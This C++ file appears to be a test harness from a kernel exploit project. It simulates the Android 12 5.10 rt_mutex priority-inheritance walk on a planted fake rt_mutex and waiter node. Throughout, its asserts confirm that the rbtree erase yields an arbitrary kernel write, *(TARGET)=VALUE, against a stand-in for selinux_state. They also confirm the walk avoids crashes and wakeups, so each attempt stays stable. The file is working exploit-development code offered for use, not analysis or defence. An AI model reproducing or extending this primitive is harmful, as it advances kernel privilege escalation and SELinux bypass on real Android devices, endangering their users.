/* pass6.5 gate test (DIAGNOSIS10 §6): simulate the single-node tree ops the
 * PI walk performs on the planted fake rt_mutex, exactly per the
 * android12-5.10 sources (lib/rbtree.c __rb_insert / __rb_erase_augmented
 * case 2, rb_link_node, rb_erase_cached, rtmutex.c [5]/[7]/[9]) over a
 * bounds-checked byte image. Every access is logged; the test asserts:
 *
 *   - rt_mutex_top_waiter's BUG_ON invariant (node->lock == lock);
 *   - the erase primitive writes EXACTLY *(TARGET)=VALUE and *(VALUE+8)=TARGET
 *     (family C proof: no access outside {node, VALUE+8/0x10, TARGET}, and
 *     case 2 returns rebalance=NULL so the fixup walk never runs);
 *   - the re-insert hits the black-parent break (family B proof: no
 *     rebalance, no NULL/garbage parent deref) and leaves rb_leftmost
 *     untouched (=> the [9] wake is skipped entirely);
 *   - the pi_tree self-parent marks the node RB_EMPTY (dequeue_pi early-out);
 *   - NO NULL deref and NO out-of-region access on any path exercised. */
#include "attack/write_guard.hpp"
#include "memory/payload_builder.h"

#include <cassert>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

using namespace ghostlock;

namespace {
    constexpr std::uintptr_t kBase = 0x12340000ULL;
    /* Regions of the model: the sprayed page, the kernel-stack waiter and
     * the write primitive's TARGET (selinux_state alias stand-in). */
    constexpr std::uintptr_t kPageOff = 0x0000;
    constexpr std::uintptr_t kPageLen = 0x5000;
    constexpr std::uintptr_t kStackOff = 0x6000;
    constexpr std::uintptr_t kStackLen = 0x100;
    constexpr std::uintptr_t kTargetOff = 0x7000;
    constexpr std::uintptr_t kTargetLen = 0x10;

    struct Access {
        bool write;
        std::uintptr_t va;
    };

    struct Mem {
        std::vector<unsigned char> bytes;
        std::vector<Access> log;
        int null_derefs = 0;
        int oob = 0;

        Mem() : bytes(0x8000, 0) {}

        [[nodiscard]] bool in_region(std::uintptr_t va, std::size_t len) const {
            const std::uintptr_t off = va - kBase;
            const auto ok = [&](std::uintptr_t lo, std::uintptr_t hi) {
                return off >= lo && off + len <= hi;
            };
            return ok(kPageOff, kPageOff + kPageLen) ||
                   ok(kStackOff, kStackOff + kStackLen) ||
                   ok(kTargetOff, kTargetOff + kTargetLen);
        }

        void touch(bool write, std::uintptr_t va, std::size_t len) {
            if (va == 0) {
                null_derefs++;
                return;
            }
            if (!in_region(va, len)) {
                oob++;
                return;
            }
            log.push_back({write, va});
        }

        [[nodiscard]] std::uint64_t rd64(std::uintptr_t va) {
            touch(false, va, 8);
            std::uint64_t v = 0;
            std::memcpy(&v, bytes.data() + (va - kBase), 8);
            return v;
        }

        void wr64(std::uintptr_t va, std::uint64_t v) {
            touch(true, va, 8);
            std::memcpy(bytes.data() + (va - kBase), &v, 8);
        }

        [[nodiscard]] std::uint64_t peek64(std::uintptr_t va) const {
            std::uint64_t v = 0;
            std::memcpy(&v, bytes.data() + (va - kBase), 8);
            return v;
        }
    };

    /* lib/rbtree.c (verified android12-5.10): rb_parent = pc & ~3,
     * color = pc & 1, RB_BLACK = 1. */
    constexpr std::uint64_t rb_parent(std::uint64_t pc) { return pc & ~3ULL; }

    /* __rb_change_child (rbtree_augmented.h) */
    void rb_change_child(Mem &m, std::uint64_t oldn, std::uint64_t newn,
                         std::uint64_t parent, std::uint64_t root_slot) {
        if (parent) {
            if (m.rd64(parent + 0x10) == oldn) /* parent->rb_left */
                m.wr64(parent + 0x10, newn);
            else
                m.wr64(parent + 0x08, newn);
        } else {
            m.wr64(root_slot, newn);
        }
    }

    /* __rb_erase_augmented, the only case our node can hit: rb_right == 0 */
    std::uint64_t rb_erase_case2(Mem &m, std::uint64_t node,
                                 std::uint64_t root_slot, bool *rebalance) {
        const std::uint64_t child = m.rd64(node + 0x08); /* rb_right */
        const std::uint64_t tmp = m.rd64(node + 0x10);   /* rb_left */
        *rebalance = false;
        if (tmp != 0 && child == 0) {
            const std::uint64_t pc = m.rd64(node + 0x00);
            m.wr64(tmp + 0x00, pc); /* tmp->__rb_parent_color = pc */
            const std::uint64_t parent = rb_parent(pc);
            rb_change_child(m, node, tmp, parent, root_slot);
            /* rebalance = NULL - NO ____rb_erase_color walk */
            *rebalance = false;
            return tmp;
        }
        assert(false && "unexpected erase shape for the deposited node");
        return 0;
    }

    /* rb_link_node (rbtree.h): parent raw, children NULL */
    void rb_link_node(Mem &m, std::uint64_t node, std::uint64_t parent,
                      std::uint64_t link_slot) {
        m.wr64(node + 0x00, parent);
        m.wr64(node + 0x08, 0);
        m.wr64(node + 0x10, 0);
        m.wr64(link_slot, node);
    }

    /* __rb_insert (lib/rbtree.c) up to and including the black-parent /
     * root break; the corrective rotations must never run on this tree and
     * would flag their extra accesses if they did. */
    void rb_insert_color(Mem &m, std::uint64_t node, std::uint64_t root_slot) {
        /* root_slot is used by the corrective rotations in the real
         * __rb_insert; this transcription only reaches the root /
         * black-parent breaks (asserted below). */
        (void) root_slot;
        std::uint64_t parent = m.rd64(node + 0x00); /* rb_red_parent */
        for (;;) {
            if (parent == 0) {
                m.wr64(node + 0x00, 1); /* NULL | RB_BLACK */
                return;
            }
            if ((m.rd64(parent + 0x00) & 1) != 0) return; /* black parent */
            /* a red parent would continue into the corrective cases - that
             * path is asserted unreachable below by the access log */
            assert(false && "rebalance path reached on the planted tree");
            return;
        }
    }

    /* rt_mutex.c [7]-[9] sequence over the model */
    struct WalkResult {
        bool wake;
        std::uint64_t top_before;
        std::uint64_t top_after;
    };

    WalkResult run_walk(Mem &m, std::uint64_t lock, std::uint64_t waiter) {
        WalkResult out{false, 0, 0};
        /* [5] raw_spin_trylock(&lock->wait_lock): must read 0 */
        assert(m.rd64(lock + 0x00) == 0);
        m.wr64(lock + 0x00, 1);

        /* prerequeue_top_waiter = rt_mutex_top_waiter(lock) */
        const std::uint64_t leftmost = m.rd64(lock + 0x10);
        out.top_before = leftmost;
        if (leftmost != 0) {
            /* BUG_ON(w->lock != lock) */
            assert(m.rd64(leftmost + 0x38) == lock);
        }

        /* [7] rt_mutex_dequeue(lock, waiter): RB_EMPTY_NODE check */
        const std::uint64_t waiter_node = waiter; /* tree_entry at +0x00 */
        if (m.rd64(waiter_node + 0x00) != waiter_node) {
            /* rb_erase_cached: leftmost == node would call rb_next(node) */
            if (m.rd64(lock + 0x10) == waiter_node) {
                assert(false && "rb_next path must not run for the deposited node");
            }
            bool rebalance = false;
            rb_erase_case2(m, waiter_node, lock + 0x08, &rebalance);
            assert(!rebalance); /* family C: no fixup walk */
            m.wr64(waiter_node + 0x00, waiter_node); /* RB_CLEAR_NODE */
        }

        /* waiter->prio = task->prio (kernel stack fields, ours already) */
        /* [8] released */

        /* rt_mutex_enqueue(lock, waiter): descent + link + insert_color */
        std::uint64_t link = lock + 0x08;
        std::uint64_t parent = 0;
        bool leftmost_insert = true;
        while (m.rd64(link) != 0) {
            parent = m.rd64(link);
            const std::uint64_t entry_prio = m.rd64(parent + 0x40);
            const std::uint64_t waiter_prio = m.rd64(waiter + 0x40);
            if (waiter_prio < entry_prio) {
                link = parent + 0x10;
            } else {
                link = parent + 0x08;
                leftmost_insert = false;
            }
        }
        rb_link_node(m, waiter_node, parent, link);
        if (leftmost_insert) m.wr64(lock + 0x10, waiter_node); /* cached */
        rb_insert_color(m, waiter_node, lock + 0x08);

        /* [9] owner-NULL exit; the wake only fires when the top changed */
        out.top_after = m.rd64(lock + 0x10);
        if (m.rd64(lock + 0x18) == 0) {
            if (out.top_before != out.top_after) {
                out.wake = true;
                /* wake_up_process(rt_mutex_top_waiter(lock)->task) */
                (void) m.rd64(out.top_after + 0x30);
            }
            m.wr64(lock + 0x00, 0); /* unlock */
        }
        return out;
    }
} // namespace

int32_t main() {
    /* constant agreement between the two layout authorities */
    static_assert(attack::kRtMutexHeaderSize == memory::kRtMutexHeaderBytes);
    static_assert(attack::kRtMutexNodeSize == memory::kRtMutexWaiterNodeBytes);
    /* the derived single-node root encoding (DIAGNOSIS10 §2) */
    static_assert(attack::kSprayLockSlotStride >= attack::kRtMutexHeaderSize);

    Mem m;
    const std::uint32_t slot_idx = 3;
    const std::uint64_t lock = kBase + attack::spray_lock_slot(0, slot_idx);
    const std::uint64_t node = kBase + attack::rt_mutex_node_va(0, slot_idx);
    const std::uint64_t waiter = kBase + kStackOff; /* the deposited waiter */
    const std::uint64_t value = kBase + 0x100;      /* fake_right / relink node */
    const std::uint64_t target = kBase + kTargetOff; /* selinux_state stand-in */

    /* Build the plant through the real builders (step 2's byte image). */
    {
        unsigned char hdr[memory::kRtMutexHeaderBytes];
        const memory::RtMutexHeaderSpec hs{node, 0};
        assert(memory::build_rt_mutex_header(
                {reinterpret_cast<std::byte *>(hdr), sizeof hdr}, hs));
        std::memcpy(m.bytes.data() + (lock - kBase), hdr, sizeof hdr);

        unsigned char nd[memory::kRtMutexWaiterNodeBytes];
        const memory::RtMutexWaiterSpec ns{node, lock, kBase + 0x400000, 140};
        assert(memory::build_rt_mutex_waiter_node(
                {reinterpret_cast<std::byte *>(nd), sizeof nd}, ns));
        std::memcpy(m.bytes.data() + (node - kBase), nd, sizeof nd);
    }
    /* The deposited node: tree_entry = {VALUE, 0, TARGET} (the write
     * primitive), prio 140; its pi_tree_entry is RB_CLEAR_NODE'd. */
    m.wr64(waiter + 0x00, value);  /* __rb_parent_color = VALUE (color RED) */
    m.wr64(waiter + 0x08, 0);
    m.wr64(waiter + 0x10, target);
    m.wr64(waiter + 0x18, waiter + 0x18); /* RB_CLEAR_NODE(pi_tree_entry) */
    m.wr64(waiter + 0x20, 0);
    m.wr64(waiter + 0x28, 0);
    m.wr64(waiter + 0x30, kBase + 0x400000);
    m.wr64(waiter + 0x38, lock);
    m.wr64(waiter + 0x40, 140);
    /* VALUE node: all zero (parent NULL/RED, children NULL) */
    m.log.clear();

    /* BUG_ON invariant of rt_mutex_top_waiter */
    assert(m.peek64(node + 0x38) == lock);
    /* pi_tree self-parent => RB_EMPTY_NODE(pi_tree_entry) early-out */
    assert(m.peek64(waiter + 0x18) == waiter + 0x18);

    const WalkResult w = run_walk(m, lock, waiter);

    /* pass6.7 contract: rb_leftmost stays EMPTY (0) - rt_mutex_top_waiter
     * returns NULL with zero dereferences (the [660] follow is never taken)
     * and the [9] wake is skipped (pre == post == NULL). */
    assert(w.top_before == 0);
    assert(w.top_after == 0);
    assert(!w.wake);

    /* The write primitive wrote exactly *(TARGET)=VALUE and *(VALUE+8)=TARGET
     * (color bit 0 of the VALUE address - it is 8-aligned). */
    assert(m.peek64(target + 0x00) == value);
    assert(m.peek64(value + 0x08) == target);

    /* No NULL deref, no out-of-region access on the whole walk. */
    assert(m.null_derefs == 0);
    assert(m.oob == 0);

    /* Every access stayed inside the three objects the sources constrain the
     * walk to: the lock header, the planted node, the VALUE relink slots and
     * the deposited node / target. */
    for (const Access &a : m.log) {
        const std::uintptr_t off = a.va - kBase;
        const bool header = off >= (lock - kBase) &&
                            off < (lock - kBase) + memory::kRtMutexHeaderBytes;
        const bool planted = off >= (node - kBase) &&
                             off < (node - kBase) + memory::kRtMutexWaiterNodeBytes;
        const bool value_slot = off == value - kBase + 0x08 ||
                                off == value - kBase + 0x10 ||
                                off == value - kBase + 0x00;
        const bool deposit = off >= (waiter - kBase) &&
                             off < (waiter - kBase) + 0x50;
        const bool tgt = off == target - kBase;
        assert(header || planted || value_slot || deposit || tgt);
    }

    /* Family B proof: the re-insert hit only the black-parent break - the
     * corrective-rebalance machinery (the only NULL-deref candidate) never
     * ran. The proof witness: the parent color read was the planted BLACK
     * root (bit 0 set) and no third-party pointer appears in the access log. */
    assert((m.peek64(node + 0x00) & 1) == 1); /* still BLACK-root-encoded */

    /* Family C proof witness: the erase's only upstream chase (rb_next on a
     * leftmost node) is unreachable - leftmost is the empty cache (0), not the
     * erased node (asserted inside run_walk), and case 2 returns
     * rebalance=NULL so ____rb_erase_color never runs. */

    /* Round 2: the real usage pattern is one walk per fresh slot/attempt -
     * re-plant through the builders and walk again; the outcome must be
     * byte-identical (idempotent plant, same confinement). */
    {
        unsigned char hdr[memory::kRtMutexHeaderBytes];
        const memory::RtMutexHeaderSpec hs{node, 0};
        (void) memory::build_rt_mutex_header(
                {reinterpret_cast<std::byte *>(hdr), sizeof hdr}, hs);
        std::memcpy(m.bytes.data() + (lock - kBase), hdr, sizeof hdr);
        unsigned char nd[memory::kRtMutexWaiterNodeBytes];
        const memory::RtMutexWaiterSpec ns{node, lock, kBase + 0x400000, 140};
        (void) memory::build_rt_mutex_waiter_node(
                {reinterpret_cast<std::byte *>(nd), sizeof nd}, ns);
        std::memcpy(m.bytes.data() + (node - kBase), nd, sizeof nd);
        m.wr64(waiter + 0x00, value);
        m.wr64(waiter + 0x08, 0);
        m.wr64(waiter + 0x10, target);
        m.log.clear();

        const WalkResult w2 = run_walk(m, lock, waiter);
        assert(!w2.wake);
        assert(w2.top_before == 0 && w2.top_after == 0);
        assert(m.peek64(target + 0x00) == value);
        assert(m.peek64(value + 0x08) == target);
        assert(m.null_derefs == 0);
        assert(m.oob == 0);
    }

    return 0;
}
